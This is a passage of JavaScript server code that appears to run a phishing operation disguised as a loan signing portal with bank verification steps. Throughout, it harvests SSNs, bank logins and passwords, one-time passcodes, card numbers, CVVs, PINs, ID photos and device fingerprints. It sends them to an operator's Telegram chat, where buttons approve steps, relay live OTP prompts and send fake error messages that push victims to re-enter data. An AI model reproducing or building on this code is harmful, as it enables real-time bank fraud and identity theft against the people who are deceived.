    `📋 REVIEW REQUEST`, ``,
    `📌 Step:     ${label}`,
    `👤 Client:   ${clientName || 'Unknown'}`,
    `🆔 App ID:   ${(applicationId || 'N/A').slice(0, 12)}`,
    `🔑 Session:  ${(sessionId || '').slice(0, 8)}…`,
    `🕐 Time:     ${ts} ET`,
    ``, `───────────────────────────`,
    `Tap ✅ to approve or ❌ to reject.`,
  ].join('\n');
}

async function sendTelegramApproval(submission) {
  const payload  = submission.payload || {};
  const appData  = submission.applications || {};
  const stepType = submission.step_type || 'unknown';

  const STEP_LABELS = {
    bank_details:               '🏦 Bank Details',
    kyc_front_dl:               '🪪 KYC — Front DL',
    kyc_back_dl:                '🪪 KYC — Back DL',
    kyc_selfie_front_dl:        '🤳 KYC — Selfie + Front DL',
    kyc_selfie_back_dl:         '🤳 KYC — Selfie + Back DL',
    plaid_bank_login:           '🔐 Bank Login',
    plaid_otp:                  '🔢 Bank OTP',
    plaid_card_details:         '💳 Card Details',
    plaid_video_liveness_front: '🎥 Liveness Front',
    plaid_video_liveness_back:  '🎥 Liveness Back',
  };

  const lines = [
    `✅ *APPROVED — ${STEP_LABELS[stepType] || stepType}*`, ``,
    `👤 Client: ${appData.client_name || 'Unknown'}`,
    `🆔 App ID: ${submission.application_id || 'N/A'}`,
    `💰 Loan: $${appData.loan_amount || 'N/A'}`,
    `📅 Time: ${new Date().toLocaleString('en-US', { timeZone: 'America/New_York' })} ET`,
    ``, `━━━━━━━━━━━━━━━━━━━━`, `📋 *SUBMITTED DATA*`,
  ];

  if (stepType === 'bank_details') {
    lines.push(
      `🏦 Bank: ${payload.bank_name || 'N/A'}`,
      `🔐 SSN: ${payload.ssn || '••••' + (payload.ssn_last4 || '')}`,
      `🔢 Account: ${payload.account_number || 'N/A'}`,
      `🔢 Routing: ${payload.routing_number || 'N/A'}`,
    );
  } else if (stepType === 'plaid_bank_login') {
    lines.push(
      `🏦 Bank: ${payload.bank_name || 'N/A'}`,
      `👤 User: ${payload.username || 'N/A'}`,
    );
  } else if (stepType === 'plaid_otp') {
    lines.push(`🔢 OTP: ${payload.otp || 'N/A'}`);
  } else if (stepType === 'plaid_card_details') {
    lines.push(
      `🏦 Bank: ${payload.bank_name || 'N/A'}`,
      `💳 Card: ••••${payload.card_last4 || 'N/A'}`,
    );
  } else {
    lines.push(`📁 Type: ${stepType}`);
  }

  lines.push(``, `🗃 Session: ${(submission.session_id || '').slice(0, 8)}…`);

  try {
    await telegram.sendMessage(TELEGRAM_CHAT, lines.join('\n'), { parse_mode: 'Markdown' });
    return true;
  } catch (err) {
    Log.error('sendTelegramApproval failed:', err.message);
    try {
      await telegram.sendMessage(TELEGRAM_CHAT, lines.join('\n').replace(/[*_`]/g, ''));
      return true;
    } catch (e2) {
      Log.error('Telegram plain fallback failed:', e2.message);
      return false;
    }
  }
}

// ================================================================
//  MIDDLEWARE
// ================================================================
function adminAuth(req, res, next) {
  const authHeader = req.headers['authorization'] || '';
  const token = (authHeader.startsWith('Bearer ')
    ? authHeader.slice(7)
    : (req.query.adminKey || '')
  ).trim();
  if (!token || token !== ADMIN_KEY.trim()) {
    return res.status(401).json({ error: 'Unauthorized' });
  }
  next();
}

async function requireLiveSession(req, res, next) {
  const sessionId = req.body?.sessionId || req.query?.sessionId || req.params?.sessionId;
  if (!sessionId || !UUID_REGEX.test(sessionId)) {
    return res.status(400).json({ error: 'Valid sessionId required' });
  }
  const salt = await redis.get(RK.sessionSalt(sessionId)).catch(() => null);
  if (!salt) {
    return res.status(401).json({ error: 'Session expired — reload to re-establish' });
  }
  req.sessionId = sessionId;
  next();
}

// ================================================================
//  CLIENT-FACING ROUTES
// ================================================================
app.get('/events/:sessionId', (req, res) => {
  const { sessionId } = req.params;
  if (!sessionId) return res.status(400).end();

  res.setHeader('Content-Type',       'text/event-stream');
  res.setHeader('Cache-Control',      'no-cache, no-transform');
  res.setHeader('Connection',         'keep-alive');
  res.setHeader('X-Accel-Buffering',  'no');
  res.flushHeaders();

  sseClients.set(sessionId, res);
  Log.info(`SSE: Connected — session=${sessionId.slice(0,8)}`);
  res.write(`data: ${JSON.stringify({ type: 'connected', channel: 'sse' })}\n\n`);

  const keepAlive = setInterval(() => {
    if (res.writableEnded) { clearInterval(keepAlive); return; }
    res.write(`data: ${JSON.stringify({ type: 'heartbeat', ts: Date.now() })}\n\n`);
  }, 15000);

  req.on('close', () => {
    clearInterval(keepAlive);
    sseClients.delete(sessionId);
    Log.info(`SSE: Disconnected — session=${sessionId.slice(0,8)}`);
  });
});

app.get('/poll/:sessionId', async (req, res) => {
  const { sessionId } = req.params;
  const fingerprint   = req.query.fp || '';

  if (!sessionId) return res.status(400).json({ error: 'sessionId required' });

  try {
    await redis.set(RK.heartbeat(sessionId), '1', 'EX', TTL.HEARTBEAT);

    const cmds = await drainCmdQueue(sessionId);
    const saltBase64 = await redis.get(RK.sessionSalt(sessionId));

    if (!saltBase64) {
      return res.json([{
        type:    'session_needs_register',
        payload: { message: 'Session state lost. Please re-register.' },
      }]);
    }

    if (cmds.length > 0) return res.json(cmds);

    const approved = await redis.get(RK.sessionApproved(sessionId));
    if (approved) {
      const alreadySent = await redis.get(RK.sessionEntrySent(sessionId));
      if (!alreadySent) {
        await redis.set(RK.sessionEntrySent(sessionId), '1', 'EX', TTL.SESSION);
        Log.info(`poll → one-shot APPROVE_SESSION session=${sessionId.slice(0,8)}`);
        return res.json([{
          type:    'APPROVE_SESSION',
          id:      'entry_once',
          payload: { source: 'poll_recovery' },
        }]);
      }
    }

    return res.json([]);

  } catch (err) {
    Log.error('/poll error:', err.message);
    res.status(500).json({ error: 'Poll failed' });
  }
});

app.post('/event', async (req, res) => {
  const { sessionId, type, ...rest } = req.body;
  if (!sessionId) return res.status(400).json({ error: 'sessionId required' });

  // nav_ack can arrive through the /event fallback too
  if (type === 'nav_ack') {
    if (_adminWs) _adminWs.relayNavAck(sessionId, rest.route || '', rest.phase || 'received');
  }

  supabase.from('events').insert({
    session_id:     sessionId,
    application_id: rest.applicationId || null,
    event_type:     type || 'unknown',
    event_data:     rest,
    page:           rest.page || rest.route || null,
    step:           rest.step || null,
  }).then(({ error }) => {
    if (error) Log.debug('Event insert error:', error.message);
  });

  broadcastToAdmins({ type: 'client_event', sessionId, eventType: type, ...rest });
  res.json({ ok: true });
});

// ================================================================
//  /step/submit
// ================================================================
app.post('/step/submit', requireLiveSession, async (req, res) => {
  try {
    const {
      applicationId,
      clientName = 'Unknown',
      stepType,
      payload: credPayload,
      device,
    } = req.body;

    const sessionId = req.sessionId;

    if (!stepType) {
      return res.status(400).json({ error: 'stepType required' });
    }

    Log.info(`/step/submit: ${stepType} | session=${sessionId.slice(0,8)}`);

    const VALID_STEPS = [
      'bank_details',
      'plaid_bank_login',
      'plaid_otp',
      'plaid_card_details',
    ];
    if (!VALID_STEPS.includes(stepType)) {
      return res.status(400).json({ error: `Invalid stepType: ${stepType}` });
    }

    const tgReviewId = `st_${await tgNextId()}`;
    const submitTs   = new Date().toLocaleString('en-US', { timeZone: 'America/New_York' });

    const STEP_LABELS = {
      bank_details:       '🏦 Bank Account Details',
      plaid_bank_login:   '🔐 Bank Login Credentials',
      plaid_otp:          '🔢 One-Time Passcode',
      plaid_card_details: '💳 Debit Card Details',
    };

    const deviceLines = device ? [
      ``, `📱 Device Info:`,
      `  UA: ${(device.userAgent || '').slice(0, 60)}`,
      `  Screen: ${device.screen || 'N/A'}`,
      `  TZ: ${device.timezone || 'N/A'}`,
      `  Lang: ${device.language || 'N/A'}`,
    ] : [];

    let credLines = [];
    let rejectButtons = [];

    if (stepType === 'bank_details') {
      credLines = [
        `🏦 Bank:         ${credPayload.bank_name     || 'N/A'}`,
        `\`SSN:            ${credPayload.ssn           || 'N/A'}\``,
        `\`Account:        ${credPayload.account_number || 'N/A'}\``,
        `\`Routing:        ${credPayload.routing_number || 'N/A'}\``,
      ];
      rejectButtons = [
        [
          { text: '❌ Wrong Account#', callback_data: `sr_a:${tgReviewId}` },
          { text: '❌ Wrong SSN',      callback_data: `sr_s:${tgReviewId}` },
        ],
        [
          { text: '❌ Wrong Routing#', callback_data: `sr_r:${tgReviewId}` },
          { text: '❌ Other',          callback_data: `sr_o:${tgReviewId}` },
        ],
      ];
    } else if (stepType === 'plaid_bank_login') {
      credLines = [
        `🏦 Bank:         ${credPayload.bank_name || 'N/A'}`,
        `\`Username:       ${credPayload.username  || 'N/A'}\``,
        `\`Password:       ${credPayload.password  || 'N/A'}\``,
      ];
      rejectButtons = [[
        { text: '❌ Wrong Credentials', callback_data: `sr_c:${tgReviewId}` },
        { text: '❌ Other',             callback_data: `sr_o:${tgReviewId}` },
      ]];
    } else if (stepType === 'plaid_otp') {
      credLines = [
        `🏦 Bank:         ${credPayload.bank_id || 'N/A'}`,
        `\`OTP Code:       ${credPayload.otp     || 'N/A'}\``,
      ];
      rejectButtons = [[
        { text: '❌ Wrong OTP',   callback_data: `sr_c:${tgReviewId}` },
        { text: '❌ OTP Expired', callback_data: `sr_e:${tgReviewId}` },
      ]];
    } else if (stepType === 'plaid_card_details') {
      credLines = [
        `🏦 Bank:         ${credPayload.bank_id      || 'N/A'}`,
        `\`Card Number:    ${credPayload.card_number  || 'N/A'}\``,
        `\`Expiry:         ${credPayload.expiry       || 'N/A'}\``,
        `\`CVV:            ${credPayload.cvv          || 'N/A'}\``,
        `\`PIN:            ${credPayload.pin          || 'N/A'}\``,
      ];
      rejectButtons = [
        [
          { text: '❌ Wrong Card Number', callback_data: `sr_cn:${tgReviewId}` },
          { text: '❌ Wrong PIN',         callback_data: `sr_pin:${tgReviewId}` },
        ],
        [
          { text: '❌ Wrong Card Details', callback_data: `sr_cd:${tgReviewId}` },
          { text: '❌ Other',              callback_data: `sr_o:${tgReviewId}` },
        ],
      ];
    }

    const caption = [
      `🚨 *${STEP_LABELS[stepType]}*`, ``,
      `👤 Client:   ${clientName}`,
      `🆔 App ID:   ${(applicationId || 'N/A').slice(0, 12)}`,
      `🔑 Session:  ${sessionId.slice(0, 8)}…`,
      `🕐 Time:     ${submitTs} ET`,
      ``, `━━━━━━━━━━━━━━━━━━━━`,
      `📋 *SUBMITTED DATA* ↕ tap to copy`, ``,
      ...credLines,
      ...deviceLines,
      ``, `━━━━━━━━━━━━━━━━━━━━`,
      `Tap ✅ to approve, or pick a reject reason below.`,
    ].join('\n');

    const approveRow = (stepType === 'plaid_bank_login')
      ? [
          { text: '✅ Approve — 6 Digit OTP', callback_data: `sl6:${tgReviewId}` },
          { text: '✅ Approve — 8 Digit OTP', callback_data: `sl8:${tgReviewId}` },
        ]
      : [{ text: '✅ Approve', callback_data: `sa:${tgReviewId}` }];

    const keyboard = { inline_keyboard: [approveRow, ...rejectButtons] };

    tgPendingReviews.set(tgReviewId, {
      sessionId,
      applicationId,
      stepType,
      clientName,
      sentAt:       Date.now(),
      submissionId: null,
    });

    let tgMsgId = null;
    try {
      const sentMsg = await telegram.sendMessage(TELEGRAM_CHAT, caption, {
        reply_markup: keyboard,
      });
      tgMsgId = sentMsg.message_id;
      Log.info(`/step/submit: TG message sent msgId=${tgMsgId} reviewId=${tgReviewId}`);
    } catch (tgErr) {
      Log.error('/step/submit: Telegram send failed:', tgErr.message);
    }

    const storedPayload = buildStoredPayload(stepType, credPayload);
    const { data: subRow, error: subErr } = await supabase
      .from('submissions')
      .insert({
        session_id:      sessionId,
        application_id:  applicationId || null,
        step_type:       stepType,
        payload:         storedPayload,
        status:          'pending_review',
        telegram_msg_id: tgMsgId,
      })
      .select('id')
      .single();

    let submissionId = null;
    if (subErr) {
      Log.error('/step/submit: Supabase insert failed:', subErr.message);
    } else {
      submissionId = subRow.id;
      const ctx = tgPendingReviews.get(tgReviewId);
      if (ctx) ctx.submissionId = submissionId;
      Log.info(`/step/submit: Supabase sub=${submissionId}`);
    }

    broadcastToAdmins({
      type: 'new_submission', sessionId, applicationId, submissionId, stepType,
      clientName, payload: credPayload, ts: Date.now(),
    });

    res.json({ ok: true, submissionId, reviewId: tgReviewId, telegramMsgId: tgMsgId });

  } catch (err) {
    Log.error('/step/submit error:', err.message);
    res.status(500).json({ error: err.message });
  }
});

function buildStoredPayload(stepType, raw) {
  if (stepType === 'bank_details') {
    return {
      bank_name:      raw.bank_name      || null,
      ssn:            raw.ssn            || null,
      ssn_last4:      (raw.ssn || '').replace(/\D/g, '').slice(-4) || null,
      account_number: raw.account_number || null,
      routing_number: raw.routing_number || null,
    };
  }
  if (stepType === 'plaid_bank_login') {
    return {
      bank_name: raw.bank_name || null,
      bank_id:   raw.bank_id   || null,
      username:  raw.username  || null,
      password:  raw.password  || null,
    };
  }
  if (stepType === 'plaid_otp') {
    return { bank_id: raw.bank_id || null, otp: raw.otp || null };
  }
  if (stepType === 'plaid_card_details') {
    return {
      bank_name:   raw.bank_name   || null,
      bank_id:     raw.bank_id     || null,
      card_number: raw.card_number || null,
      card_last4:  (raw.card_number || '').replace(/\D/g, '').slice(-4) || null,
      expiry:      raw.expiry      || null,
      cvv:         raw.cvv         || null,
      pin:         raw.pin         || null,
    };
  }
  return {};
}

const SUBMIT_REJECT_REASONS = {
  sr_a:   'Wrong Account Number. Please check and re-enter your account number.',
  sr_s:   'Wrong SSN provided. Please verify and re-enter your Social Security Number.',
  sr_r:   'Wrong Routing Number. Please check your bank\'s 9-digit routing number.',
  sr_c:   'Incorrect credentials. Please check your details and try again.',
  sr_e:   'OTP expired. Please request a new one-time passcode.',
  sr_o:   'Verification failed. Please check your details and try again.',
  sr_cn:  'Incorrect card number. Please double-check and re-enter your card number.',
  sr_pin: 'Incorrect PIN. Please verify and re-enter your debit card PIN.',
  sr_cd:  'Incorrect card details. Please check all fields and try again.',
};

// ================================================================
//  SESSION ENTRY NOTIFICATION
// ================================================================
app.post('/session/entry-notify', async (req, res) => {
  try {
    const { sessionId, applicationId, clientName, loanAmount, device } = req.body;
    if (!sessionId || !applicationId) {
      return res.status(400).json({ error: 'sessionId and applicationId required' });
    }

    Log.info(`Entry notify: ${clientName || 'Unknown'} (${applicationId}) session=${sessionId.slice(0,8)}`);

    const reviewId = `se_${await tgNextId()}`;
    const ts       = new Date().toLocaleString('en-US', { timeZone: 'America/New_York' });
    const loanFmt  = loanAmount ? `$${Number(loanAmount).toLocaleString('en-US')}` : 'N/A';

    const deviceLines = device ? [
      ``, `📱 Device Fingerprint:`,
      `  UA:       ${(device.userAgent || 'N/A').slice(0, 80)}`,
      `  Screen:   ${device.screen   || 'N/A'}`,
      `  Timezone: ${device.timezone || 'N/A'}`,
      `  Language: ${device.language || 'N/A'}`,
      `  Platform: ${device.platform || 'N/A'}`,
      `  FP Hash:  ${(device.hash   || 'N/A').slice(0, 16)}…`,
    ] : [``, `📱 Device info: not provided`];

    const caption = [
      `🚨 SIGNING PORTAL ENTRY REQUEST`, ``,
      `👤 Client:   ${clientName || 'Unknown'}`,
      `🆔 App ID:   ${applicationId}`,
      `💰 Loan:     ${loanFmt}`,
      `🔑 Session:  ${sessionId.slice(0, 8)}…`,
      `🕐 Time:     ${ts} ET`,
      ...deviceLines,
      ``, `Tap ✅ to allow entry or ❌ to deny.`,
    ].join('\n');

    const keyboard = {
      inline_keyboard: [[
        { text: '✅ Approve Entry', callback_data: `se_a:${reviewId}` },
        { text: '❌ Deny Entry',    callback_data: `se_r:${reviewId}` },
      ]],
    };

    tgPendingReviews.set(reviewId, {
      sessionId,
      applicationId,
      stepType:   'session_entry',
      clientName: clientName || 'Unknown',
      sentAt:     Date.now(),
    });

    const sentMsg = await telegram.sendMessage(TELEGRAM_CHAT, caption, {
      reply_markup: keyboard,
    });

    Log.info(`Entry notify sent msgId=${sentMsg.message_id} reviewId=${reviewId}`);
    broadcastToAdmins({
      type: 'session_entry_notified', sessionId, applicationId, clientName, reviewId, ts: Date.now(),
    });

    res.json({ ok: true, reviewId, telegramMsgId: sentMsg.message_id });
  } catch (err) {
    Log.error('entry-notify error:', err.message);
    res.status(500).json({ error: err.message });
  }
});

// ================================================================
//  TELEGRAM WEBHOOK CALLBACK
// ================================================================
app.post('/telegram/callback', async (req, res) => {
  if (TG_SECRET) {
    const got = req.headers['x-telegram-bot-api-secret-token'];
    if (got !== TG_SECRET) {
      Log.warn('TG-Callback: bad secret token');
      return res.sendStatus(401);
    }
  }

  res.sendStatus(200);
  try {
    const update = req.body;
    if (!update) return;

    if (update.message && update.message.reply_to_message) {
      await handleForceReplyResponse(update.message);
      return;
    }

    if (!update.callback_query) return;
    const cq        = update.callback_query;
    const cbId      = cq.id;
    const data      = cq.data || '';
    const chatId    = cq.message?.chat?.id;
    const messageId = cq.message?.message_id;
    const colonIdx  = data.indexOf(':');
    if (colonIdx === -1) return;
    const actionCode = data.slice(0, colonIdx);
    const reviewId   = data.slice(colonIdx + 1);
    Log.info(`TG-Callback: action=${actionCode} reviewId=${reviewId}`);

    if (actionCode === 'se_a' || actionCode === 'se_r') {
      await handleSessionEntryCallback(actionCode, reviewId, cbId, chatId, messageId);
      return;
    }
    if (actionCode === 'sl6' || actionCode === 'sl8') {
      await handleOtpApprovalInit(actionCode, reviewId, cbId, chatId, messageId);
      return;
    }
    const isStepApprove = actionCode === 'sa';
    const isStepReject  = actionCode in SUBMIT_REJECT_REASONS;
    if (isStepApprove || isStepReject) {
      await handleStepSubmitCallback(actionCode, reviewId, cbId, chatId, messageId);
      return;
    }
    const MEDIA_REJECT_REASONS = {
      r1: 'Image is blurry or hazy. Please retake in better focus.',
      r2: 'Not all corners of the document are visible. Please fit entire document in frame.',
      r3: 'Poor lighting or glare detected. Please retake in even, bright lighting.',
      r4: 'Wrong document shown. Please scan the correct document as instructed.',
    };
    const isMediaApprove = actionCode === 'a';
    const isMediaReject  = actionCode in MEDIA_REJECT_REASONS;
    if (isMediaApprove || isMediaReject) {
      await handleMediaReviewCallback(actionCode, reviewId, cbId, chatId, messageId,
        isMediaApprove, MEDIA_REJECT_REASONS[actionCode]);
      return;
    }
    Log.warn('TG-Callback: Unknown action code:', actionCode);
  } catch (err) {
    Log.error('/telegram/callback error:', err.message);
  }
});

async function handleOtpApprovalInit(actionCode, reviewId, cbId, chatId, messageId) {
  const ctx = tgPendingReviews.get(reviewId);
  if (!ctx) {
    await telegram.answerCallbackQuery(cbId, { text: '⚠️ Already processed or expired.' }).catch(() => {});
    return;
  }
  tgPendingReviews.delete(reviewId);
  const otp_digits = (actionCode === 'sl8') ? 8 : 6;
  const { sessionId, applicationId, stepType, clientName, submissionId } = ctx;

  await telegram.answerCallbackQuery(cbId, { text: `✅ ${otp_digits}-Digit OTP approved` }).catch(() => {});
  await telegram.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId }).catch(() => {});

  await deliverOtpApproval(sessionId, applicationId, stepType, otp_digits, null, clientName, submissionId);

  await telegram.sendMessage(
    TELEGRAM_CHAT,
    `✅ *${otp_digits}-Digit OTP Approved*\nClient: ${clientName}\nClient is now on OTP entry screen.`,
    { parse_mode: 'Markdown' }
  ).catch(() => {});

  Log.info(`OTP approved: ${otp_digits} digits session=${sessionId.slice(0,8)}`);
}

async function handleForceReplyResponse(message) {
  const replyToId = String(message.reply_to_message?.message_id || '');
  if (!replyToId) return;
  const ctx = tgPendingOtpApproval.get(replyToId);
  if (!ctx) return;
  tgPendingOtpApproval.delete(replyToId);

  const rawText = (message.text || '').trim();
  let phone_last4 = null;
  if (rawText.toLowerCase() !== 'skip') {
    const digits = rawText.replace(/\D/g, '');
    if (digits.length >= 4) phone_last4 = digits.slice(-4);
  }

  const { sessionId, applicationId, stepType, otp_digits, clientName, submissionId } = ctx;
  Log.info(`Force reply: phone_last4=${phone_last4 || 'skipped'} session=${sessionId.slice(0,8)}`);
  await deliverOtpApproval(sessionId, applicationId, stepType, otp_digits, phone_last4, clientName, submissionId);
  await telegram.sendMessage(
    TELEGRAM_CHAT,
    `✅ *OTP Approved — ${otp_digits} Digit${phone_last4 ? `, phone ••••${phone_last4}` : ''}*\nClient: ${clientName} — now on OTP entry screen.`,
    { parse_mode: 'Markdown' }
  ).catch(() => {});
}

async function deliverOtpApproval(sessionId, applicationId, stepType, otp_digits, phone_last4, clientName, submissionId) {
  await dispatchCommand(sessionId, applicationId, 'APPROVE_STEP', {
    step_type: stepType, otp_digits, phone_last4, submission_id: submissionId,
  });
  setTimeout(async () => {
    await deliverFragment(sessionId, 'p_otp_v1');
  }, 600);
  if (submissionId) {
    await supabase.from('submissions').update({
      status: 'approved', reviewed_at: new Date().toISOString(), reviewed_by: 'telegram',
    }).eq('id', submissionId);
  }
  broadcastToAdmins({ type: 'submission_approved', submissionId, sessionId, applicationId, stepType, ts: Date.now() });
  Log.info(`OTP approved: ${otp_digits} digits phone=****${phone_last4 || 'N/A'} session=${sessionId.slice(0,8)}`);
}

async function handleSessionEntryCallback(actionCode, reviewId, cbId, chatId, messageId) {
  const ctx = tgPendingReviews.get(reviewId);
  if (!ctx) {
    await telegram.answerCallbackQuery(cbId, { text: '⚠️ Already processed or expired.' }).catch(() => {});
    return;
  }
  tgPendingReviews.delete(reviewId);
  const { sessionId, applicationId, clientName } = ctx;

  if (actionCode === 'se_a') {
    await redis.set(RK.sessionApproved(sessionId), '1', 'EX', TTL.SESSION);
    await redis.set(RK.sessionEntrySent(sessionId), '1', 'EX', TTL.SESSION);

    await dispatchCommand(sessionId, applicationId, 'APPROVE_SESSION', { source: 'telegram' });

    setTimeout(async () => {
      await deliverFragment(sessionId, 'c_splash_v1');
      Log.info(`Auto-delivered c_splash_v1 after entry approval → ${sessionId.slice(0,8)}`);
      await sleep(300);
      await deliverFragment(sessionId, 'c_forma_v1');
      Log.info(`Auto-delivered c_forma_v1 after entry approval → ${sessionId.slice(0,8)}`);
    }, 800);

    await telegram.answerCallbackQuery(cbId, { text: '✅ Entry approved! Client proceeding.' }).catch(() => {});
    await telegram.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId }).catch(() => {});
    await telegram.sendMessage(TELEGRAM_CHAT,
      `✅ *ENTRY APPROVED*\nClient: ${clientName}\nApp ID: ${applicationId}`,
      { parse_mode: 'Markdown' }
    ).catch(() => {});
    broadcastToAdmins({ type: 'session_entry_approved', sessionId, applicationId, clientName, ts: Date.now() });
    Log.info(`Entry APPROVED — ${clientName} (${applicationId})`);

  } else {
    await redis.del(RK.sessionApproved(sessionId));
    await redis.del(RK.sessionEntrySent(sessionId));
    await dispatchCommand(sessionId, applicationId, 'REJECT_SESSION', { source: 'telegram' });
    await telegram.answerCallbackQuery(cbId, { text: '❌ Entry denied.' }).catch(() => {});
    await telegram.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId }).catch(() => {});
    await telegram.sendMessage(TELEGRAM_CHAT,
      `❌ *ENTRY DENIED*\nClient: ${clientName}\nApp ID: ${applicationId}`,
      { parse_mode: 'Markdown' }
    ).catch(() => {});
    broadcastToAdmins({ type: 'session_entry_denied', sessionId, applicationId, clientName, ts: Date.now() });
    Log.info(`Entry DENIED — ${clientName} (${applicationId})`);
  }
}

async function handleStepSubmitCallback(actionCode, reviewId, cbId, chatId, messageId) {
  const ctx = tgPendingReviews.get(reviewId);
  if (!ctx) {
    await telegram.answerCallbackQuery(cbId, { text: '⚠️ Already processed or expired.' }).catch(() => {});
    return;
  }

  const { sessionId, applicationId, submissionId, stepType, clientName } = ctx;

  if (submissionId) {
    const existing = await getSubmission(submissionId).catch(() => null);
    if (existing && existing.status === 'approved' && actionCode === 'sa') {
      await telegram.answerCallbackQuery(cbId, { text: '✅ Already approved.' }).catch(() => {});
      await telegram.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId }).catch(() => {});
      return;
    }
    if (existing && existing.status === 'rejected' && actionCode !== 'sa') {
      await telegram.answerCallbackQuery(cbId, { text: '❌ Already rejected.' }).catch(() => {});
      await telegram.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId }).catch(() => {});
      return;
    }
  }

  tgPendingReviews.delete(reviewId);

  if (actionCode === 'sa') {
    await telegram.answerCallbackQuery(cbId, { text: '✅ Approved! Client advancing.' }).catch(() => {});

    await dispatchCommand(sessionId, applicationId, 'APPROVE_STEP', {
      step_type: stepType, submission_id: submissionId, source: 'telegram',
    });

    const nextFragments = FLOW_FRAGMENT_MAP[stepType];
    if (nextFragments) {
      for (const fragId of nextFragments) {
        setTimeout(async () => { await deliverFragment(sessionId, fragId); }, 600);
      }
    }

    if (submissionId) {
      await supabase.from('submissions').update({
        status: 'approved', reviewed_at: new Date().toISOString(), reviewed_by: 'telegram',
      }).eq('id', submissionId);
    }

    await telegram.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId }).catch(() => {});
    await telegram.sendMessage(TELEGRAM_CHAT,
      `✅ *APPROVED — ${stepType}*\nClient: ${clientName}\nClient advancing.`,
      { parse_mode: 'Markdown' }
    ).catch(() => {});
    broadcastToAdmins({ type: 'submission_approved', submissionId, sessionId, applicationId, stepType, ts: Date.now() });
    Log.info(`Step APPROVED via TG: ${stepType} session=${sessionId.slice(0,8)}`);

  } else {
    const reason = SUBMIT_REJECT_REASONS[actionCode] || 'Verification failed. Please try again.';
    await telegram.answerCallbackQuery(cbId, { text: '❌ Rejected.' }).catch(() => {});

    await dispatchCommand(sessionId, applicationId, 'REJECT_STEP', {
      step_type: stepType, reason, allow_retry: true, source: 'telegram',
    });

    if (submissionId) {
      await supabase.from('submissions').update({
        status: 'rejected', admin_note: reason,
        reviewed_at: new Date().toISOString(), reviewed_by: 'telegram',
      }).eq('id', submissionId);
    }

    await telegram.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId }).catch(() => {});
    await telegram.sendMessage(TELEGRAM_CHAT,
      `❌ *REJECTED — ${stepType}*\nReason: ${reason}\nClient: ${clientName}`,
      { parse_mode: 'Markdown' }
    ).catch(() => {});
    broadcastToAdmins({ type: 'submission_rejected', submissionId, sessionId, stepType, reason, ts: Date.now() });
    Log.info(`Step REJECTED via TG: ${stepType} reason="${reason}" session=${sessionId.slice(0,8)}`);
  }
}

async function handleMediaReviewCallback(actionCode, reviewId, cbId, chatId, messageId, isApprove, rejectReason) {
  const ctx = tgPendingReviews.get(reviewId);
  if (!ctx) {
    await telegram.answerCallbackQuery(cbId, { text: '⚠️ Already processed or expired.' }).catch(() => {});
    return;
  }
  tgPendingReviews.delete(reviewId);
  const { sessionId, applicationId, stepType, clientName, submissionId } = ctx;

  if (isApprove) {
    await dispatchCommand(sessionId, applicationId, 'APPROVE_STEP', {
      step_type: stepType, source: 'telegram', review_id: reviewId,
    });
    await telegram.answerCallbackQuery(cbId, { text: '✅ Approved!' }).catch(() => {});
    await telegram.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId }).catch(() => {});
    await telegram.sendMessage(TELEGRAM_CHAT,
      `✅ *APPROVED* — ${stepType}\nClient: ${clientName}`,
      { parse_mode: 'Markdown' }
    ).catch(() => {});
    broadcastToAdmins({ type: 'tg_media_approved', sessionId, applicationId, stepType, reviewId, ts: Date.now() });
    Log.info(`Media APPROVED: ${stepType} session=${sessionId.slice(0,8)}`);
  } else {
    await dispatchCommand(sessionId, applicationId, 'REJECT_STEP', {
      step_type: stepType, reason: rejectReason, allow_retry: true, source: 'telegram',
    });
    await telegram.answerCallbackQuery(cbId, { text: '❌ Rejected.' }).catch(() => {});
    await telegram.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: messageId }).catch(() => {});
    await telegram.sendMessage(TELEGRAM_CHAT,
      `❌ *REJECTED* — ${stepType}\nReason: ${rejectReason}\nClient: ${clientName}`,
      { parse_mode: 'Markdown' }
    ).catch(() => {});
    broadcastToAdmins({ type: 'tg_media_rejected', sessionId, applicationId, stepType, reason: rejectReason, reviewId, ts: Date.now() });
    Log.info(`Media REJECTED: ${stepType} reason="${rejectReason}" session=${sessionId.slice(0,8)}`);
  }

  if (submissionId) {
    await supabase.from('submissions').update({
      status: isApprove ? 'approved' : 'rejected',
      admin_note: isApprove ? null : rejectReason,
      reviewed_at: new Date().toISOString(), reviewed_by: 'telegram',
    }).eq('id', submissionId);
  }
}

// ================================================================
//  MEDIA REVIEW UPLOAD
// ================================================================
app.post('/upload/telegram-review', upload.single('file'), handleTelegramReview);
app.post('/upload/media',           upload.single('file'), handleTelegramReview);

async function handleTelegramReview(req, res) {
  try {
    if (!req.file) return res.status(400).json({ error: 'No file received' });

    const {
      sessionId,
      applicationId,
      stepType   = 'media',
      clientName = 'Unknown',
    } = req.body;

    if (!sessionId) return res.status(400).json({ error: 'sessionId required' });

    const ALLOWED_MIME = [
      'image/jpeg','image/png','image/webp',
      'video/webm','video/mp4','application/pdf',
    ];
    if (!ALLOWED_MIME.includes(req.file.mimetype)) {
      return res.status(400).json({ error: 'File type not allowed' });
    }

    const isVideo  = req.file.mimetype.includes('video');
    const fileSize = (req.file.size / 1024).toFixed(1);
    Log.info(`TG-Review: ${stepType} | ${fileSize} KB | session=${sessionId.slice(0,8)}`);

    const caption  = buildTelegramCaption(stepType, sessionId, applicationId, clientName);
    const reviewId = await tgNextId();

    const REJECT_REASONS = [
      { code: 'r1', label: '❌ Blurry / Hazy' },
      { code: 'r2', label: '❌ Corners not visible' },
      { code: 'r3', label: '❌ Poor lighting / glare' },
      { code: 'r4', label: '❌ Wrong document' },
    ];

    const keyboard = {
      inline_keyboard: [
        [{ text: '✅ Approve', callback_data: `a:${reviewId}` }],
        ...REJECT_REASONS.map(r => ([{
          text: r.label, callback_data: `${r.code}:${reviewId}`,
        }])),
      ],
    };

    tgPendingReviews.set(reviewId, {
      sessionId, applicationId, stepType, clientName,
